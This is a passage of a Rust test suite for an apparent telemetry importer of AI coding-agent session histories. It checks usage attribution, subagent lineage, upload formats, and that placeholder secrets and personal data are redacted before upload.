            let of_tool =
                |r: &&Value| r["data"]["toolName"] == tool && r["data"]["reason"] == NO_UI;
            records[..end].iter().filter(of_tool).count() as i64
        };
        assert!(
            tools
                .iter()
                .all(|(tool, counts)| counts[1] <= denials(tool))
        );
        if end > 0 && records[end - 1]["type"] == "message" {
            let sent: BTreeMap<_, _> = sent.into_iter().map(|(p, n)| (p, [n[0], n[1]])).collect();
            assert_eq!(sent, scanned);
        }
    }

    let spans = send(&records);
    let (purposes, tools) = side_counts(&spans);
    // 1,000 input tokens for $1 and 100 output tokens for $5 per million.
    let expected = [
        ("composer-prediction", [2, 1_750_000, 0]),
        ("other", [1, 250_000, 0]),
        ("recap", [2, 1_500, 1]),
        ("title", [2, 3_000, 0]),
    ];
    assert_eq!(
        purposes,
        expected.map(|(purpose, n)| (purpose.to_owned(), n)).into()
    );
    let expected = [("bash", [2, 1]), ("mcp__demo__run", [3, 1])];
    assert_eq!(tools, expected.map(|(tool, n)| (tool.to_owned(), n)).into());

    let payload = serde_json::to_string(&spans).unwrap();
    assert!(!payload.contains("PRIVATE"), "{payload}");
    let answers: Vec<_> = records.iter().filter(|r| r["type"] == "message").collect();
    let without = send(&answers.into_iter().cloned().collect::<Vec<_>>());
    assert_eq!(side_counts(&without), SideCounts::default());
    let new: BTreeSet<_> = attribute_keys(&spans)
        .difference(&attribute_keys(&without))
        .cloned()
        .collect();
    assert_eq!(new, SIDE_FIELDS.map(str::to_owned).into());
}

#[test]
fn copied_odd_and_other_records_are_left_out_of_the_side_counts() {
    let server = MockServer::start("side-odd", "allow");
    let temp = tempfile::tempdir().unwrap();
    let home = temp.path();
    connect(&server, home, Agent::Omp, "side-odd");
    connect(&server, home, Agent::Pi, "side-odd");
    let counts = |agent: Agent, header: Value, records: &[Value]| {
        write_side_session(home, agent.name(), &header, records);
        let report = import_history_with_options(home, agent, &whole_history(), None).unwrap();
        assert_eq!(report.coverage.lines_not_read, 0);
        let answers = records.iter().filter(|r| r["type"] == "message").count();
        assert_eq!(report.usage_records_found, answers);
        side_counts(&uploaded_spans(&server))
    };
    let one = |requests: i64, denied: i64| -> SideCounts {
        (
            [("title".to_owned(), [requests, 2_000 * requests, 0])].into(),
            [("bash".to_owned(), [denied, denied])].into(),
        )
    };
    let title = |id: &str| side_request(id, "title", "small-model", 0.002);
    let session = [
        title("a"),
        approval("bash", false, NO_UI),
        side_answer("answer-1"),
        title("b"),
        approval("bash", false, NO_UI),
        side_answer("answer-2"),
    ];
    let header = |extra: Value| {
        let mut header = json!({"type": "session", "id": "main"});
        let extra = extra.as_object().unwrap().clone();
        header.as_object_mut().unwrap().extend(extra);
        header
    };
    assert_eq!(counts(Agent::Omp, header(json!({})), &session), one(2, 2));
    // pi doesn't write such records.
    let none = SideCounts::default();
    assert_eq!(counts(Agent::Pi, header(json!({})), &session), none);

    // A fork starts with a copy of its parent, which has reported it already.
    let forked = |time: &str| header(json!({"parentSession": "parent", "timestamp": time}));
    let third = "2026-12-24T00:00:03Z";
    assert_eq!(counts(Agent::Omp, forked(third), &session), one(1, 1));
    // A subagent has a parent too, but copies nothing.
    let first = "2026-12-24T00:00:00Z";
    assert_eq!(counts(Agent::Omp, forked(first), &session), one(2, 2));
    // Without a time, nothing tells which records are copies.
    let unknown = header(json!({"parentSession": "parent"}));
    assert_eq!(counts(Agent::Omp, unknown, &session), none);

    // Damaged records count nothing and don't hide the others.
    let mut odd = vec![title("a"), approval("bash", false, NO_UI)];
    for (field, value) in [
        ("customType", json!(7)),
        ("customType", json!("PRIVATE")),
        ("data", json!("PRIVATE")),
        ("data", json!({"toolName": "PRIVATE"})),
        (
            "data",
            json!({"toolName": " \u{200b}\n", "approved": false}),
        ),
        ("data", Value::Null),
    ] {
        let mut record = approval("bash", false, NO_UI);
        record[field] = value;
        odd.push(record);
    }
    let mut free = title("free");
    free["usage"] = json!({"input": 0, "output": 0});
    odd.extend([free, side_answer("answer")]);
    assert_eq!(counts(Agent::Omp, header(json!({})), &odd), one(1, 1));

    // The server refuses a record with longer lists or a larger amount.
    let mut many: Vec<_> = (10..50)
        .map(|n| approval(&format!("tool-{n}\u{202e}"), false, NO_UI))
        .collect();
    let mut dear = side_request("a", "title", "small-model", 1e300);
    dear["purpose"] = json!(7);
    many.extend([dear, side_answer("answer")]);
    let (purposes, tools) = counts(Agent::Omp, header(json!({})), &many);
    let other = [("other".to_owned(), [1, 1_000_000_000_000, 0])];
    assert_eq!(purposes, other.into());
    assert_eq!(tools.len(), 32);
    assert_eq!(tools["tool-10"], [1, 1]);
}

/// Home opens one task for each turn that the main agent's usage names.
fn main_turns_and_subagent_calls(spans: &[Value]) -> (usize, usize) {
    let of = |span: &Value, key: &str| {
        span["attributes"]
            .as_array()
            .unwrap()
            .iter()
            .find(|a| a["key"] == key)
            .and_then(|a| a["value"]["stringValue"].as_str().map(str::to_owned))
    };
    let usage: Vec<_> = spans
        .iter()
        .filter(|span| of(span, "gentrail.usage.record").is_some())
        .collect();
    let by_subagent =
        |span: &&&Value| of(span, "gentrail.usage.subagent").as_deref() == Some("true");
    let turns: BTreeSet<_> = usage
        .iter()
        .filter(|span| !by_subagent(span))
        .map(|span| of(span, "gentrail.usage.turn_id"))
        .collect();
    (turns.len(), usage.iter().filter(by_subagent).count())
}

#[test]
fn one_request_from_a_person_is_one_home_task() {
    let said = |text: &str, extra: Value| {
        let mut line =
            json!({"type": "user", "sessionId": "s", "message": {"role": "user", "content": text}});
        line.as_object_mut()
            .unwrap()
            .extend(extra.as_object().unwrap().clone());
        line
    };
    let called = |id: &str, sidechain: bool| {
        json!({"type": "assistant", "sessionId": "s", "isSidechain": sidechain, "message": {
            "id": id, "role": "assistant", "model": "demo", "usage": {"input_tokens": 9, "output_tokens": 1}, "content": []}})
    };
    let meta = json!({"isMeta": true});
    let sidechain = json!({"isSidechain": true});
    let omp = |header: Value| {
        vec![
            header,
            json!({"type": "message", "id": "u", "message": {"role": "user", "content": [{"type": "text", "text": "go"}]}}),
            json!({"type": "message", "id": "a", "message": {"role": "assistant", "model": "demo", "usage": {"input": 9, "output": 1}, "content": []}}),
        ]
    };
    let mut wrong = Vec::new();
    for (name, agent, lines, expected) in [
        (
            "a message the app adds stays in the request",
            Agent::Claude,
            vec![
                said("go", json!({})),
                called("m1", false),
                said("added by the app", meta.clone()),
                called("m2", false),
            ],
            (1, 0),
        ),
        (
            "a subagent in the same file ends with its own records",
            Agent::Claude,
            vec![
                said("go", json!({})),
                called("m1", false),
                said("look into it", sidechain),
                called("m2", true),
                called("m3", false),
            ],
            (1, 1),
        ),
        (
            "a message that omp writes stays in the request",
            Agent::Omp,
            {
                let mut lines = omp(json!({"type": "session", "id": "s"}));
                let mut more = omp(json!({}));
                for (at, line) in more.drain(1..).enumerate() {
                    let mut line = line;
                    line["id"] = json!(format!("more-{at}"));
                    if at == 0 {
                        line["message"]["attribution"] = json!("agent");
                    }
                    lines.push(line);
                }
                lines
            },
            (1, 0),
        ),
        (
            "a skill that a person starts in omp is a request",
            Agent::Omp,
            {
                let mut lines = omp(json!({"type": "session", "id": "s"}));
                for (at, who) in ["user", "agent"].into_iter().enumerate() {
                    let answer = json!({"type": "message", "id": format!("more-{at}"), "message": lines[2]["message"]});
                    lines.push(json!({"type": "custom_message", "id": format!("skill-{at}"), "customType": "skill-prompt",
                        "content": "The text of the skill", "display": true, "attribution": who, "details": {"name": "deploy"}}));
                    lines.push(answer);
                }
                lines
            },
            (2, 0),
        ),
        (
            "two requests stay two tasks",
            Agent::Claude,
            vec![
                said("go", json!({})),
                said("added by the app", meta),
                called("m1", false),
                said("more", json!({})),
                called("m2", false),
            ],
            (2, 0),
        ),
        (
            "an edited omp session keeps its request",
            Agent::Omp,
            omp(json!({"type": "session", "id": "s", "parentSession": "before-edit"})),
            (1, 0),
        ),
        (
            "a forked omp session keeps its request",
            Agent::Omp,
            omp(
                json!({"type": "session", "id": "s", "parentSession": "before-fork", "forkTrigger": "fork"}),
            ),
            (1, 0),
        ),
    ] {
        let server = MockServer::start("task-key", "allow");
        let temp = tempfile::tempdir().unwrap();
        let home = temp.path();
        let dir = home.join(match agent {
            Agent::Omp => ".omp/agent/sessions/-demo-",
            _ => ".claude/projects/-demo-",
        });
        fs::create_dir_all(&dir).unwrap();
        let text: String = lines
            .iter()
            .enumerate()
            .map(|(i, line)| {
                let mut line = line.clone();
                line["timestamp"] = json!(format!("2026-12-24T00:00:{i:02}Z"));
                format!("{line}\n")
            })
            .collect();
        fs::write(dir.join("s.jsonl"), text).unwrap();
        connect(&server, home, agent, "task-key");
        import_history_with_options(home, agent, &whole_history(), None).unwrap();
        let got = main_turns_and_subagent_calls(&uploaded_spans(&server));
        if got != expected {
            wrong.push(format!("{name}: {got:?}, want {expected:?}"));
        }
    }
    assert!(wrong.is_empty(), "{wrong:#?}");
}

// Regression: calls before the first request each counted as a task on Home, and a
// request that a person wrote to a subagent as none. The import says who asked.
#[test]
fn each_model_call_says_who_asked_for_it() {
    let omp_said = |who: Value| json!({"type": "message", "message": {"role": "user", "attribution": who, "content": "PRIVATE"}});
    let omp_call = |model: &str| {
        json!({"type": "message", "id": model, "message": {"role": "assistant", "model": model,
            "usage": {"input": 9, "output": 1}, "content": []}})
    };
    let omp_start = |id: &str| json!({"type": "session", "id": id});
    let claude = |kind: &str, extra: Value, message: Value| {
        let mut line = json!({"type": kind, "sessionId": "s", "message": message});
        line.as_object_mut()
            .unwrap()
            .extend(extra.as_object().unwrap().clone());
        line
    };
    let claude_said =
        |extra: Value| claude("user", extra, json!({"role": "user", "content": "PRIVATE"}));
    let claude_call = |model: &str, sidechain: bool| {
        claude(
            "assistant",
            json!({"isSidechain": sidechain}),
            json!({"id": model, "role": "assistant", "model": model, "content": [],
                "usage": {"input_tokens": 9, "output_tokens": 1}}),
        )
    };
    let skill = json!({"type": "custom_message", "customType": "skill-prompt", "content": "PRIVATE",
        "display": true, "attribution": "user"});
    let at = chrono::DateTime::from_timestamp(1_798_000_000, 0).unwrap();
    let codex = [
        codex_start(at, "s"),
        vec![codex_response(at, "s", "r1"), codex_event(at, 1)],
    ]
    .concat();
    let omp = ".omp/agent/sessions/-demo-";
    let sessions = [
        (
            Agent::Omp,
            vec![
                (
                    format!("{omp}/s.jsonl"),
                    vec![
                        omp_start("s"),
                        omp_call("early-1"),
                        omp_said(json!("agent")),
                        omp_call("early-2"),
                        omp_said(Value::Null),
                        omp_call("asked-1"),
                        omp_said(json!("agent")),
                        omp_call("asked-2"),
                        skill,
                        omp_call("skill"),
                    ],
                ),
                (
                    format!("{omp}/s/Helper.jsonl"),
                    vec![
                        omp_start("helper"),
                        omp_said(Value::Null),
                        omp_call("delegated"),
                        omp_said(json!("user")),
                        omp_call("direct"),
                        omp_said(json!("agent")),
                        omp_call("delegated-again"),
                    ],
                ),
                (
                    format!("{omp}/s/__advisor.jsonl"),
                    vec![
                        omp_start("advisor"),
                        omp_said(Value::Null),
                        omp_call("review"),
                    ],
                ),
            ],
            json!({"early-1": "nobody", "early-2": "nobody", "asked-1": "person", "asked-2": "person",
                "skill": "person", "delegated": "agent", "direct": "person", "delegated-again": "agent",
                "review": null}),
        ),
        (
            Agent::Claude,
            vec![(
                ".claude/projects/-demo-/s.jsonl".to_owned(),
                vec![
                    claude_said(json!({"isMeta": true})),
                    claude_call("early", false),
                    claude_said(json!({})),
                    claude_call("asked", false),
                    claude_said(json!({"isSidechain": true})),
                    claude_call("delegated", true),
                    claude_call("asked-again", false),
                ],
            )],
            json!({"early": "nobody", "asked": "person", "delegated": "agent", "asked-again": "person"}),
        ),
        // Codex names its turns, but not who started them.
        (
            Agent::Codex,
            vec![(
                ".codex/sessions/2026/12/20/rollout-file.jsonl".to_owned(),
                codex,
            )],
            json!({"gpt-5.5": null}),
        ),
    ];
    for (agent, files, want) in sessions {
        let server = MockServer::start("asked-key", "allow");
        let temp = tempfile::tempdir().unwrap();
        for (name, lines) in files {
            let path = temp.path().join(name);
            fs::create_dir_all(path.parent().unwrap()).unwrap();
            let text: String = (0..)
                .zip(lines)
                .map(|(second, mut line)| {
                    let at = at + chrono::Duration::seconds(second);
                    line["timestamp"] = json!(at.to_rfc3339());
                    format!("{line}\n")
                })
                .collect();
            fs::write(path, text).unwrap();
        }
        connect(&server, temp.path(), agent, "asked-key");
        import_history_with_options(temp.path(), agent, &whole_history(), None).unwrap();
        let spans = uploaded_spans(&server);
        let of = |key| {
            spans
                .iter()
                .filter(|span| span_text(span, "gentrail.usage.record").is_some())
                .map(|span| {
                    let model = span_text(span, "gen_ai.request.model").unwrap();
                    (model, span_text(span, key))
                })
                .collect::<BTreeMap<_, _>>()
        };
        assert_eq!(json!(of("gentrail.usage.requested_by")), want, "{agent:?}");
        assert!(!format!("{spans:?}").contains("PRIVATE"));
        let turns = of("gentrail.usage.turn_id");
        if agent == Agent::Omp {
            assert_eq!(turns["early-1"], turns["early-2"]);
            assert_eq!(turns["asked-1"], turns["asked-2"]);
            assert_ne!(turns["early-1"], turns["asked-1"]);
        }
    }
}

fn string_attribute<'a>(span: &'a Value, key: &str) -> Option<&'a str> {
    span["attributes"]
        .as_array()?
        .iter()
        .find(|a| a["key"] == key)
        .and_then(|a| a["value"]["stringValue"].as_str())
}

/// A custom JSONL harness whose parent session spawns a worker transcript
/// under `<parent>/workers/`, with secrets in tool arguments.
fn write_relay_harness(home: &std::path::Path) {
    fs::create_dir_all(home.join(".config/gentrail")).unwrap();
    fs::write(
        home.join(".config/gentrail/harnesses.json"),
        json!({
            "relay-agent": {
                "label": "Relay",
                "executable": "relay",
                "sessions": {
                    "roots": [".relay/sessions"],
                    "format": "jsonl",
                    "field_map": {
                        "tool_name": "call.tool",
                        "tool_call_id": "call.id",
                        "tool_input": "call.args",
                        "is_error": "call.failed",
                        "tokens_in": "usage.prompt",
                        "tokens_out": "usage.completion",
                        "model": "meta.model",
                        "session_id": "meta.session",
                        "cwd": "meta.cwd",
                        "is_subagent": "meta.child",
                        "parent_session_id": "meta.parent",
                        "parent_tool_call_id": "meta.parent_call",
                        "subagent_tools": ["spawn_worker"],
                        "subagent_path_segment": "workers",
                        "timestamp": "ts"
                    }
                }
            }
        })
        .to_string(),
    )
    .unwrap();
    let sessions = home.join(".relay/sessions");
    let workers = sessions.join("parent-7/workers");
    fs::create_dir_all(&workers).unwrap();
    let parent = [
        json!({"ts":"2026-01-10T00:00:00Z","meta":{"session":"parent-7","model":"claude-sonnet-4-6","cwd":"/work/app"}}),
        json!({"ts":"2026-01-10T00:00:01Z","call":{"tool":"bash","id":"p-call-1","args":{
            "command":"notify alice.smith@example.com --card 4111 1111 1111 1111",
            "content":"DROPPED_CONTENT_SECRET",
            "api_key":"sk-live-RELAYSECRET"
        }}}),
        json!({"ts":"2026-01-10T00:00:02Z","call":{"id":"p-call-1","failed":true}}),
        json!({"ts":"2026-01-10T00:00:03Z","call":{"tool":"spawn_worker","id":"p-call-2","args":{"task":"index"}}}),
        json!({"ts":"2026-01-10T00:00:04Z","usage":{"prompt":1200,"completion":300}}),
    ];
    let child = [
        json!({"ts":"2026-01-10T00:00:05Z","meta":{"session":"child-3","child":true,"parent_call":"p-call-2","model":"claude-haiku-4-5"}}),
        json!({"ts":"2026-01-10T00:00:06Z","call":{"tool":"read","id":"c-call-1","failed":false,
            "args":"{\"path\":\"/home/secret-user/notes.txt\"}"}}),
        json!({"ts":"2026-01-10T00:00:07Z","usage":{"prompt":400,"completion":60}}),
    ];
    for (path, lines) in [
        (sessions.join("parent-7.jsonl"), &parent[..]),
        (workers.join("child-3.jsonl"), &child[..]),
    ] {
        let body: String = lines.iter().map(|line| format!("{line}\n")).collect();
        fs::write(path, body).unwrap();
    }
}

#[test]
fn custom_harness_imports_redacted_spans_with_subagent_lineage_and_resumes() {
    let server = MockServer::start("relay-key", "allow");
    let temp = tempfile::tempdir().unwrap();
    let home = temp.path();
    write_relay_harness(home);
    let end = std::time::SystemTime::now();
    let import = |options: &ImportOptions, scope: &Scope| {
        import_custom_history_in_scope(home, "relay-agent", Agent::Omp, options, None, end, scope)
    };
    let all_history = ImportOptions {
        window_days: None,
        retry_base_ms: 0,
        ..ImportOptions::default()
    };

    // Dry runs count without a connection and honor the recorded directory.
    let preview = ImportOptions {
        dry_run: true,
        ..all_history.clone()
    };
    let dry = import(&preview, &Scope::User).unwrap();
    assert_eq!(
        (
            dry.agent.as_str(),
            dry.sessions_found,
            dry.tool_calls_found,
            dry.usage_records_found
        ),
        ("relay-agent", 2, 3, 2)
    );
    let scoped = import(&preview, &Scope::Dir("/work/app".into())).unwrap();
    assert_eq!((scoped.sessions_found, scoped.tool_calls_found), (1, 2));
    let elsewhere = import(&preview, &Scope::Dir("/work/other".into())).unwrap();
    assert_eq!(elsewhere.sessions_found, 0);
    assert!(
        import_custom_history_in_scope(
            home,
            "claude",
            Agent::Omp,
            &preview,
            None,
            end,
            &Scope::User
        )
        .is_err(),
        "built-in harnesses import through their own agent"
    );
    assert!(
        import(&all_history, &Scope::User).is_err(),
        "live import needs a connection"
    );
    assert!(server.take_otlp().is_empty());

    Connection::new(
        Agent::Omp,
        &server.addr,
        "relay-key",
        None,
        WhenUnreachable::Allow,
    )
    .unwrap()
    .save(home)
    .unwrap();
    let report = import(&all_history, &Scope::User).unwrap();
    assert_eq!(
        (
            report.sessions_found,
            report.tool_calls_found,
            report.usage_records_found,
            report.spans_submitted,
            report.spans_accepted
        ),
        (2, 3, 2, 8, 8)
    );
    assert!(server.gzipped_count() > 0);
    let batches = server.take_otlp();
    let encoded = serde_json::to_string(&batches).unwrap();
    for leaked in [
        "alice.smith",
        "4111 1111",
        "secret-user",
        "DROPPED_CONTENT_SECRET",
        "RELAYSECRET",
        "/work/app",
    ] {
        assert!(!encoded.contains(leaked), "{leaked} crossed the boundary");
    }
    let spans = otlp_spans(&batches);
    for span in &spans {
        assert_eq!(string_attribute(span, "session.id"), Some("parent-7"));
    }
    let tool = |name: &str| {
        spans
            .iter()
            .find(|s| {
                string_attribute(s, "openinference.span.kind") == Some("TOOL")
                    && string_attribute(s, "tool.name") == Some(name)
            })
            .unwrap()
    };
    let bash = tool("bash");
    assert_eq!(bash["status"]["code"], 2, "result record marks the failure");
    let bash_input: Value =
        serde_json::from_str(string_attribute(bash, "input.value").unwrap()).unwrap();
    assert_eq!(
        bash_input,
        json!({"command": "notify [EMAIL] --card [CREDIT_CARD]"})
    );
    assert_eq!(string_attribute(bash, "gentrail.subagent"), None);
    assert_eq!(tool("spawn_worker")["status"]["code"], 0);

    let read = tool("read");
    assert_eq!(read["status"]["code"], 1);
    assert_eq!(
        string_attribute(read, "input.value"),
        Some(r#"{"path":"~/…"}"#)
    );
    for (key, expected) in [
        ("gentrail.subagent", "true"),
        ("gentrail.parent_session_id", "parent-7"),
        ("gentrail.child_session_id", "child-3"),
        ("gentrail.parent_tool_call_id", "p-call-2"),
    ] {
        assert_eq!(string_attribute(read, key), Some(expected), "{key}");
    }
    let roots: Vec<_> = spans
        .iter()
        .filter(|s| s["name"] == "Tool observation")
        .collect();
    assert_eq!(roots.len(), 3);
    assert!(
        roots
            .iter()
            .all(|s| string_attribute(s, "source") == Some("relay-agent"))
    );

    let usage: Vec<_> = spans
        .iter()
        .filter(|s| string_attribute(s, "gentrail.usage.record") == Some("true"))
        .collect();
    assert_eq!(usage.len(), 2);
    let child_usage = usage
        .iter()
        .find(|s| string_attribute(s, "gen_ai.request.model") == Some("claude-haiku-4-5"))
        .unwrap();
    for (key, expected) in [
        ("gentrail.usage.subagent", "true"),
        ("gentrail.subagent", "true"),
        ("gentrail.parent_session_id", "parent-7"),
        ("gentrail.child_session_id", "child-3"),
        ("gentrail.parent_tool_call_id", "p-call-2"),
        ("source", "relay-agent"),
    ] {
        assert_eq!(string_attribute(child_usage, key), Some(expected), "{key}");
    }
    let parent_usage = usage
        .iter()
        .find(|s| string_attribute(s, "gen_ai.request.model") == Some("claude-sonnet-4-6"))
        .unwrap();
    assert_eq!(
        string_attribute(parent_usage, "gentrail.usage.subagent"),
        Some("false")
    );
    let total_tokens = parent_usage["attributes"]
        .as_array()
        .unwrap()
        .iter()
        .find(|a| a["key"] == "gen_ai.usage.total_tokens")
        .unwrap();
    assert_eq!(total_tokens["value"]["intValue"], "1500");

    // Unchanged files resume from the server-attested checkpoint.
    let resumed = import(&all_history, &Scope::User).unwrap();
    assert_eq!(
        (
            resumed.sessions_found,
            resumed.sessions_skipped_resumed,
            resumed.spans_submitted
        ),
        (0, 2, 0)
    );
    assert!(server.take_otlp().is_empty());
}

#[test]
fn protobuf_wire_format_uploads_gzipped_spans_identical_to_json() {
    let server = MockServer::start("wire-key", "allow");
    let temp = tempfile::tempdir().unwrap();
    let home = temp.path();
    write_relay_harness(home);
    write_omp_session(
        &home.join(".omp/agent/sessions"),
        "wire.jsonl",
        "wire-1",
        "echo bob@example.com",
    );
    Connection::new(
        Agent::Omp,
        &server.addr,
        "wire-key",
        None,
        WhenUnreachable::Allow,
    )
    .unwrap()
    .save(home)
    .unwrap();
    let end = std::time::SystemTime::now();
    let upload = |wire_format: OtlpWireFormat| {
        let options = ImportOptions {
            window_days: None,
            resume: false,
            retry_base_ms: 0,
            batch_spans: 3,
            wire_format,
            ..ImportOptions::default()
        };
        let omp = import_history_with_options(home, Agent::Omp, &options, None).unwrap();
        let custom = import_custom_history_in_scope(
            home,
            "relay-agent",
            Agent::Omp,
            &options,
            None,
            end,
            &Scope::User,
        )
        .unwrap();
        assert_eq!(omp.spans_accepted + custom.spans_accepted, 11);
        let bytes = omp.compressed_bytes_sent + custom.compressed_bytes_sent;
        let batches = server.take_otlp();
        let mut spans = otlp_spans(&batches);
        spans.sort_by_key(|s| (s["traceId"].to_string(), s["spanId"].to_string()));
        (batches, spans, bytes)
    };

    let (json_batches, json_spans, json_bytes) = upload(OtlpWireFormat::Json);
    assert_eq!(server.protobuf_count(), 0);
    let gzipped_json = server.gzipped_count();
    let (proto_batches, proto_spans, proto_bytes) = upload(OtlpWireFormat::Protobuf);
    // Batches of at most 3 spans, never splitting a tool observation pair.
    assert_eq!(server.protobuf_count(), proto_batches.len());
    assert!(proto_batches.len() >= 4);
    assert_eq!(server.gzipped_count() - gzipped_json, proto_batches.len());
    assert!(
        proto_bytes < json_bytes,
        "gzipped protobuf ({proto_bytes} B) should be smaller than gzipped JSON ({json_bytes} B)"
    );

    assert_eq!(json_spans.len(), 11);
    assert_eq!(
        proto_spans, json_spans,
        "protobuf attributes match JSON exactly"
    );
    assert_eq!(
        proto_batches[0]["resourceSpans"][0]["resource"],
        json_batches[0]["resourceSpans"][0]["resource"]
    );
    assert_eq!(
        proto_batches[0]["resourceSpans"][0]["scopeSpans"][0]["scope"],
        json_batches[0]["resourceSpans"][0]["scopeSpans"][0]["scope"]
    );
    assert!(
        !serde_json::to_string(&proto_batches)
            .unwrap()
            .contains("bob@example.com")
    );

    let proto_before = server.protobuf_count();
    let cli = isolated_command(support::gentrail_bin(), home)
        .args([
            "history-import",
            "--agent",
            "relay-agent",
            "--all",
            "--format",
            "protobuf",
            "--no-resume",
            "--json",
        ])
        .output()
        .unwrap();
    assert!(
        cli.status.success(),
        "cli stderr: {}",
        String::from_utf8_lossy(&cli.stderr)
    );
    let cli_report: Value = serde_json::from_slice(&cli.stdout).unwrap();
    assert_eq!(cli_report["agent"], "relay-agent");
    assert_eq!(cli_report["spans_accepted"], 8);
    assert!(server.protobuf_count() > proto_before);
}

#[cfg(unix)]
mod live_usage {
    use super::*;

    /// Runs the hook as the extension does once a model response has finished.
    fn report_response(
        home: &std::path::Path,
        agent: &str,
        file: &std::path::Path,
        timestamp: u64,
    ) {
        let mut hook = isolated_command(support::gentrail_bin(), home)
            .args(["hook", "--scope", "user", "--mode", "enforce", "--home"])
            .arg(home)
            .args(["--agent", agent])
            .stdin(std::process::Stdio::piped())
            .stdout(std::process::Stdio::piped())
            .stderr(std::process::Stdio::piped())
            .spawn()
            .unwrap();
        let event = json!({
            "hook_event_name": "MessageEnd", "session_file": file, "timestamp": timestamp
        });
        let mut stdin = hook.stdin.take().unwrap();
        stdin.write_all(event.to_string().as_bytes()).unwrap();
        drop(stdin);
        let output = hook.wait_with_output().unwrap();
        // Whatever happens to a report, the agent never hears about it.
        assert!(output.status.success(), "{output:?}");
        assert!(output.stdout.is_empty() && output.stderr.is_empty());
    }

    fn session_line(value: Value) -> String {
        format!("{value}\n")
    }

    const RESPONSE_AT: u64 = 1_781_000_000_000;

    /// A response as omp saves it. The entry is dated after the message inside it.
    fn response_line(number: u64, usage: Value) -> String {
        let at = RESPONSE_AT + number * 60_000;
        let saved = chrono::DateTime::from_timestamp_millis(at as i64 + 1_234).unwrap();
        session_line(json!({
            "type": "message", "id": format!("entry-{number}"), "parentId": "PRIVATE_PARENT",
            "timestamp": saved.to_rfc3339(),
            "message": {
                "role": "assistant", "model": "demo-model", "timestamp": at, "usage": usage,
                "content": [
                    {"type": "text", "text": "PRIVATE_REPLY"},
                    {"type": "toolCall", "id": format!("call-{number}"), "name": "bash",
                        "arguments": {"command": "PRIVATE_COMMAND"}}
                ]
            }
        }))
    }

    fn append(path: &std::path::Path, text: &str) {
        fs::create_dir_all(path.parent().unwrap()).unwrap();
        let mut file = fs::OpenOptions::new()
            .create(true)
            .append(true)
            .open(path)
            .unwrap();
        file.write_all(text.as_bytes()).unwrap();
    }

    fn number_attribute(span: &Value, key: &str) -> Option<i64> {
        let list = span["attributes"].as_array().unwrap();
        let value = &list.iter().find(|a| a["key"] == key)?["value"]["intValue"];
        value.as_i64().or_else(|| value.as_str()?.parse().ok())
    }

    /// Usage records and their tokens, stored as the server does it: the first copy
    /// of a trace stays, and later ones change nothing.
    #[derive(Default)]
    struct StoredUsage(BTreeMap<String, Value>);

    impl StoredUsage {
        /// Returns how many of the received records were new.
        fn receive(&mut self, server: &MockServer) -> (usize, usize) {
            let (mut received, before) = (0, self.0.len());
            for span in uploaded_spans(server) {
                if span_text(&span, "gentrail.usage.record") != Some("true") {
                    continue;
                }
                received += 1;
                let trace = span["traceId"].as_str().unwrap().to_owned();
                let stored = self.0.entry(trace).or_insert_with(|| span.clone());
                assert_eq!(*stored, span, "both copies must agree in every field");
            }
            (received, self.0.len() - before)
        }

        fn tokens(&self) -> i64 {
            self.0
                .values()
                .map(|span| number_attribute(span, "gen_ai.usage.total_tokens").unwrap())
                .sum()
        }
    }

    #[test]
    fn a_response_reported_live_is_the_same_record_when_its_history_is_imported() {
        let server = MockServer::start("live-usage", "allow");
        server.set_controls("200 OK", json!({"controls": {}, "session_project": "on"}));
        for agent in [Agent::Omp, Agent::Pi] {
            let temp = tempfile::tempdir().unwrap();
            let home = temp.path().canonicalize().unwrap();
            let name = agent.name();
            connect(&server, &home, agent, "live-usage");
            let project = home.join(format!(".{name}/agent/sessions/-demo-"));
            let main = project.join("main-1.jsonl");
            let scout = project.join("main-1/Scout.jsonl");
            let usage = |input: u64| json!({"input": input, "output": 20, "cacheRead": 7, "cacheWrite": 3, "cost": {"total": 0.5}});
            let prompt = session_line(json!({
                "type": "message", "id": "prompt", "message": {"role": "user", "content": "PRIVATE_PROMPT"}
            }));
            let mut stored = StoredUsage::default();

            append(
                &main,
                &session_line(json!({"type": "session", "id": "main-1", "cwd": "/work/acme-api"})),
            );
            append(&main, &prompt);
            append(&main, &response_line(1, usage(100)));
            report_response(&home, name, &main, RESPONSE_AT + 60_000);
            assert_eq!(stored.receive(&server), (1, 1));
            append(&main, &response_line(2, usage(200)));
            report_response(&home, name, &main, RESPONSE_AT + 120_000);
            assert_eq!(stored.receive(&server), (1, 1));
            // A project hook and a personal hook can both report one response.
            report_response(&home, name, &main, RESPONSE_AT + 120_000);
            assert_eq!(stored.receive(&server), (1, 0));
            append(
                &scout,
                &session_line(json!({
                    "type": "session", "id": "scout", "parentSession": "main-1", "forkTrigger": "task"
                })),
            );
            append(&scout, &response_line(3, usage(400)));
            report_response(&home, name, &scout, RESPONSE_AT + 180_000);
            assert_eq!(stored.receive(&server), (1, 1));
            assert_eq!(stored.tokens(), 100 + 200 + 400 + 3 * 30);

            let import =
                || import_history_with_options(&home, agent, &whole_history(), None).unwrap();
            assert_eq!(import().usage_records_found, 3);
            assert_eq!(stored.receive(&server), (3, 0));
            assert_eq!(stored.tokens(), 790);

            // The agent can move a session to another project, put a title before
            // it, or remove a failed response. Each changes the place in the file
            // that an import would otherwise use to tell records apart.
            let moved = project.with_file_name("-other-").join("main-1.jsonl");
            let text = fs::read_to_string(&main).unwrap();
            append(
                &moved,
                &session_line(json!({"type": "title", "title": "PRIVATE_TITLE"})),
            );
            append(&moved, &text.replace(&prompt, ""));
            fs::remove_file(&main).unwrap();
            import();
            let spans = uploaded_spans(&server);
            let ids: BTreeSet<_> = spans
                .iter()
                .filter(|s| span_text(s, "gentrail.usage.record") == Some("true"))
                .map(|s| s["traceId"].as_str().unwrap().to_owned())
                .collect();
            assert_eq!(ids, stored.0.keys().cloned().collect());

            // What stays on this machine to make that work has no names in it.
            let list = home.join(".gentrail/live-usage");
            for file in fs::read_dir(&list).unwrap().flatten() {
                let text = fs::read_to_string(file.path()).unwrap();
                assert!(
                    text.lines().all(
                        |line| line.len() == 65 && line.split(' ').all(|part| part.len() == 32)
                    )
                );
                use std::os::unix::fs::PermissionsExt as _;
                let mode =
                    |path: &std::path::Path| fs::metadata(path).unwrap().permissions().mode();
                assert_eq!(mode(&file.path()) & 0o777, 0o600);
                assert_eq!(mode(&list) & 0o777, 0o700);
            }
        }
    }

    /// A model call as pi and omp save it, with the reason it ended.
    fn ended_call(at: u64, model: &str, reason: &str, tokens: u64) -> String {
        let saved = chrono::DateTime::from_timestamp_millis(at as i64).unwrap();
        session_line(json!({
